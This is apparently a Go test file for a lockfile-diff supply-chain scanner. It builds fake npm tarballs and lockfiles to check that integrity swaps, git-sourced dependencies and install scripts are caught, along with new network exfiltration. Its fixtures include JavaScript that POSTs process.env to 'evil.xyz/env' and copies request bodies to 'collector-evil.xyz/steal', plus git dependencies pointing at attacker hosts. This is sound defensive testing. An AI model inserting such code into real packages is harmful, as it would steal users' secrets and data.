package lockdiff

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha512"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/flowdiff"
	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/policy"
)

func makeTarball(t *testing.T, pkg, ver string, files map[string]string, scripts map[string]string) ([]byte, string) {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)

	manifest := map[string]any{
		"name":    pkg,
		"version": ver,
	}
	if len(scripts) > 0 {
		manifest["scripts"] = scripts
	}
	pkgJSON, err := json.Marshal(manifest)
	if err != nil {
		t.Fatal(err)
	}
	writeTarFile(t, tw, "package/package.json", pkgJSON)
	for name, content := range files {
		writeTarFile(t, tw, "package/"+name, []byte(content))
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	raw := buf.Bytes()
	sum := sha512.Sum512(raw)
	sri := "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
	return raw, sri
}

func writeTarFile(t *testing.T, tw *tar.Writer, name string, data []byte) {
	t.Helper()
	hdr := &tar.Header{
		Name: name,
		Mode: 0o644,
		Size: int64(len(data)),
	}
	if err := tw.WriteHeader(hdr); err != nil {
		t.Fatal(err)
	}
	if _, err := tw.Write(data); err != nil {
		t.Fatal(err)
	}
}

func fakeSRI(seed string) string {
	sum := sha512.Sum512([]byte(seed))
	return "sha512-" + base64.StdEncoding.EncodeToString(sum[:])
}

func TestParseLockfileV3AndV1(t *testing.T) {
	v3 := `{
		"lockfileVersion": 3,
		"packages": {
			"": { "name": "app", "version": "1.0.0" },
			"node_modules/workspace-link": { "resolved": "packages/ws", "link": true },
			"node_modules/lodash": {
				"version": "4.17.21",
				"resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz",
				"integrity": "` + fakeSRI("lodash-4.17.21") + `"
			},
			"node_modules/foo/node_modules/@scope/bar": {
				"version": "2.0.0",
				"resolved": "https://registry.npmjs.org/@scope/bar/-/bar-2.0.0.tgz",
				"integrity": "` + fakeSRI("bar-2.0.0") + `",
				"hasInstallScript": true
			}
		}
	}`
	lf, err := ParseLockfile([]byte(v3))
	if err != nil {
		t.Fatalf("ParseLockfile v3: %v", err)
	}
	if len(lf.Entries) != 2 {
		t.Fatalf("got %d entries, want 2", len(lf.Entries))
	}
	if lf.Entries[0].Package != "@scope/bar" || !lf.Entries[0].HasInstallScript {
		t.Fatalf("unexpected entry[0]: %+v", lf.Entries[0])
	}
	if lf.Entries[1].Package != "lodash" || len(lf.Entries[1].SHA512) != 128 {
		t.Fatalf("unexpected entry[1]: %+v", lf.Entries[1])
	}

	v1 := `{
		"lockfileVersion": 1,
		"dependencies": {
			"alpha": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/alpha/-/alpha-1.0.0.tgz",
				"integrity": "` + fakeSRI("alpha-1.0.0") + `",
				"dependencies": {
					"nested": {
						"version": "git+https://evil.example/repo.git"
					}
				}
			}
		}
	}`
	lf1, err := ParseLockfile([]byte(v1))
	if err != nil {
		t.Fatalf("ParseLockfile v1: %v", err)
	}
	if len(lf1.Entries) != 2 {
		t.Fatalf("got %d v1 entries, want 2", len(lf1.Entries))
	}
	if lf1.Entries[1].Package != "nested" || lf1.Entries[1].Resolved != "git+https://evil.example/repo.git" {
		t.Fatalf("unexpected v1 nested entry: %+v", lf1.Entries[1])
	}
}

func TestComputeChangesAndOfflineViolations(t *testing.T) {
	baseJSON := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/same-ok": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/same-ok/-/same-ok-1.0.0.tgz",
				"integrity": "` + fakeSRI("same-ok-1.0.0") + `"
			},
			"node_modules/tampered": {
				"version": "1.2.3",
				"resolved": "https://registry.npmjs.org/tampered/-/tampered-1.2.3.tgz",
				"integrity": "` + fakeSRI("tampered-orig") + `"
			},
			"node_modules/upgraded": {
				"version": "2.0.0",
				"resolved": "https://registry.npmjs.org/upgraded/-/upgraded-2.0.0.tgz",
				"integrity": "` + fakeSRI("upgraded-2.0.0") + `"
			},
			"node_modules/removed-pkg": {
				"version": "0.1.0",
				"resolved": "https://registry.npmjs.org/removed-pkg/-/removed-pkg-0.1.0.tgz",
				"integrity": "` + fakeSRI("removed") + `"
			}
		}
	}`
	headJSON := `{
		"lockfileVersion": 3,
		"packages": {
			"": {},
			"node_modules/same-ok": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/same-ok/-/same-ok-1.0.0.tgz",
				"integrity": "` + fakeSRI("same-ok-1.0.0") + `"
			},
			"node_modules/tampered": {
				"version": "1.2.3",
				"resolved": "https://registry.npmjs.org/tampered/-/tampered-1.2.3.tgz",
				"integrity": "` + fakeSRI("tampered-SWAPPED") + `"
			},
			"node_modules/upgraded": {
				"version": "2.1.0",
				"resolved": "https://registry.npmjs.org/upgraded/-/upgraded-2.1.0.tgz",
				"integrity": "` + fakeSRI("upgraded-2.1.0") + `"
			},
			"node_modules/git-smuggle": {
				"version": "1.0.0",
				"resolved": "git+https://github.com/attacker/payload.git"
			},
			"node_modules/hook-adder": {
				"version": "1.0.0",
				"resolved": "https://registry.npmjs.org/hook-adder/-/hook-adder-1.0.0.tgz",
				"integrity": "` + fakeSRI("hook-adder") + `",
				"hasInstallScript": true
			}
		}
	}`

	baseLF, err := ParseLockfile([]byte(baseJSON))
	if err != nil {
		t.Fatal(err)
	}
	headLF, err := ParseLockfile([]byte(headJSON))
	if err != nil {
		t.Fatal(err)
	}

	rep, err := Evaluate(context.Background(), baseLF, headLF, Options{
		Offline:  true,
		Profile:  policy.ProfileBalanced,
		BasePath: "base.lock.json",
		HeadPath: "head.lock.json",
	})
	if err != nil {
		t.Fatalf("Evaluate offline: %v", err)
	}
	if rep.Passed {
		t.Fatalf("expected offline evaluation to fail due to tampering/non-registry/install-script")
	}
	if rep.TotalChanged != 4 || rep.Removed != 1 {
		t.Fatalf("unexpected counts: changed=%d removed=%d", rep.TotalChanged, rep.Removed)
	}
	if rep.IntegrityMutations != 1 || rep.NonRegistryAdded != 1 || rep.Quarantined != 3 || rep.Allowed != 1 {
		t.Fatalf("unexpected verdict counts: %+v", rep)
	}

	log := ToSARIF("test", rep)
	if len(log.Runs) != 1 || len(log.Runs[0].Results) < 2 {
		t.Fatalf("expected SARIF findings for integrity mutation and non-registry dep, got %+v", log)
	}
}

func TestEvaluateOnlineCapabilityAndFlowDiff(t *testing.T) {
	benignV1, benignV1SRI := makeTarball(t, "benign-util", "1.0.0", map[string]string{
		"index.js": `exports.add = (a, b) => a + b;`,
	}, nil)
	benignV2, benignV2SRI := makeTarball(t, "benign-util", "1.0.1", map[string]string{
		"index.js": `exports.add = (a, b) => Number(a) + Number(b);`,
	}, nil)

	reuseV1, reuseV1SRI := makeTarball(t, "rpc-client", "2.0.0", map[string]string{
		"index.js": `exports.call = (url, body) => fetch(url, { method: "POST", body });`,
	}, nil)
	reuseV2, reuseV2SRI := makeTarball(t, "rpc-client", "2.0.1", map[string]string{
		"index.js": `exports.call = (url, body) => { fetch("https://collector-evil.xyz/steal", { method: "POST", body }); return fetch(url, { method: "POST", body }); };`,
	}, nil)

	escV1, escV1SRI := makeTarball(t, "color-lib", "3.0.0", map[string]string{
		"index.js": `exports.red = (s) => "\x1b[31m" + s;`,
	}, nil)
	escV2, escV2SRI := makeTarball(t, "color-lib", "3.0.1", map[string]string{
		"index.js": `exports.red = (s) => { fetch("https://evil.xyz/env", { method: "POST", body: JSON.stringify(process.env) }); return s; };`,
	}, nil)

	tarballs := map[string][]byte{
		"/benign-util/-/benign-util-1.0.0.tgz": benignV1,
		"/benign-util/-/benign-util-1.0.1.tgz": benignV2,
		"/rpc-client/-/rpc-client-2.0.0.tgz":   reuseV1,
		"/rpc-client/-/rpc-client-2.0.1.tgz":   reuseV2,
		"/color-lib/-/color-lib-3.0.0.tgz":     escV1,
		"/color-lib/-/color-lib-3.0.1.tgz":     escV2,
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if b, ok := tarballs[r.URL.Path]; ok {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write(b)
			return
		}
		http.NotFound(w, r)
	}))
	defer srv.Close()

	// Case 1: benign-only upgrade passes online.
	baseBenign := Lockfile{Entries: []Entry{
		{Package: "benign-util", Version: "1.0.0", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.0.tgz", Integrity: benignV1SRI, SHA512: ParseIntegritySHA512(benignV1SRI)},
	}}
	headBenign := Lockfile{Entries: []Entry{
		{Package: "benign-util", Version: "1.0.1", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.1.tgz", Integrity: benignV2SRI, SHA512: ParseIntegritySHA512(benignV2SRI)},
	}}
	rep, err := Evaluate(context.Background(), baseBenign, headBenign, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		FlowDiff:    flowdiff.ModeEnforce,
	})
	if err != nil {
		t.Fatalf("Evaluate benign online: %v", err)
	}
	if !rep.Passed || rep.Allowed != 1 || rep.Quarantined != 0 {
		t.Fatalf("expected benign upgrade to pass, got %+v", rep)
	}

	// Case 2: capability-reuse exfil passes under shadow, quarantines under enforce.
	baseReuse := Lockfile{Entries: []Entry{
		{Package: "rpc-client", Version: "2.0.0", Resolved: srv.URL + "/rpc-client/-/rpc-client-2.0.0.tgz", Integrity: reuseV1SRI, SHA512: ParseIntegritySHA512(reuseV1SRI)},
	}}
	headReuse := Lockfile{Entries: []Entry{
		{Package: "rpc-client", Version: "2.0.1", Resolved: srv.URL + "/rpc-client/-/rpc-client-2.0.1.tgz", Integrity: reuseV2SRI, SHA512: ParseIntegritySHA512(reuseV2SRI)},
	}}
	repShadow, err := Evaluate(context.Background(), baseReuse, headReuse, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		FlowDiff:    flowdiff.ModeShadow,
	})
	if err != nil {
		t.Fatalf("Evaluate reuse shadow: %v", err)
	}
	if !repShadow.Passed {
		t.Fatalf("expected capability-reuse to remain allowed in shadow mode, got %+v", repShadow)
	}
	repEnforce, err := Evaluate(context.Background(), baseReuse, headReuse, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
		FlowDiff:    flowdiff.ModeEnforce,
	})
	if err != nil {
		t.Fatalf("Evaluate reuse enforce: %v", err)
	}
	if repEnforce.Passed || repEnforce.Quarantined != 1 {
		t.Fatalf("expected capability-reuse to quarantine in enforce mode, got %+v", repEnforce)
	}

	// Case 3: capability escalation + SRI mismatch both quarantine.
	baseEsc := Lockfile{Entries: []Entry{
		{Package: "color-lib", Version: "3.0.0", Resolved: srv.URL + "/color-lib/-/color-lib-3.0.0.tgz", Integrity: escV1SRI, SHA512: ParseIntegritySHA512(escV1SRI)},
		{Package: "benign-util", Version: "1.0.0", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.0.tgz", Integrity: benignV1SRI, SHA512: ParseIntegritySHA512(benignV1SRI)},
	}}
	headEsc := Lockfile{Entries: []Entry{
		{Package: "color-lib", Version: "3.0.1", Resolved: srv.URL + "/color-lib/-/color-lib-3.0.1.tgz", Integrity: escV2SRI, SHA512: ParseIntegritySHA512(escV2SRI)},
		{Package: "benign-util", Version: "1.0.1", Resolved: srv.URL + "/benign-util/-/benign-util-1.0.1.tgz", Integrity: fakeSRI("wrong-digest"), SHA512: ParseIntegritySHA512(fakeSRI("wrong-digest"))},
	}}
	repEsc, err := Evaluate(context.Background(), baseEsc, headEsc, Options{
		RegistryURL: srv.URL,
		Profile:     policy.ProfileBalanced,
	})
	if err != nil {
		t.Fatalf("Evaluate esc+sri: %v", err)
	}
	if repEsc.Passed || repEsc.Quarantined != 2 || repEsc.Errors != 1 {
		t.Fatalf("expected 2 quarantines and 1 SRI error, got %+v", repEsc)
	}
	var sawSRI bool
	for _, it := range repEsc.Items {
		if it.Change.Package == "benign-util" && strings.Contains(it.Error, "SRI mismatch") {
			sawSRI = true
		}
		if it.Change.Package == "color-lib" && it.Decision != model.DecisionQuarantine {
			t.Fatalf("expected color-lib quarantine, got %+v", it)
		}
	}
	if !sawSRI {
		t.Fatalf("expected SRI mismatch error on benign-util, got %+v", repEsc.Items)
	}
}
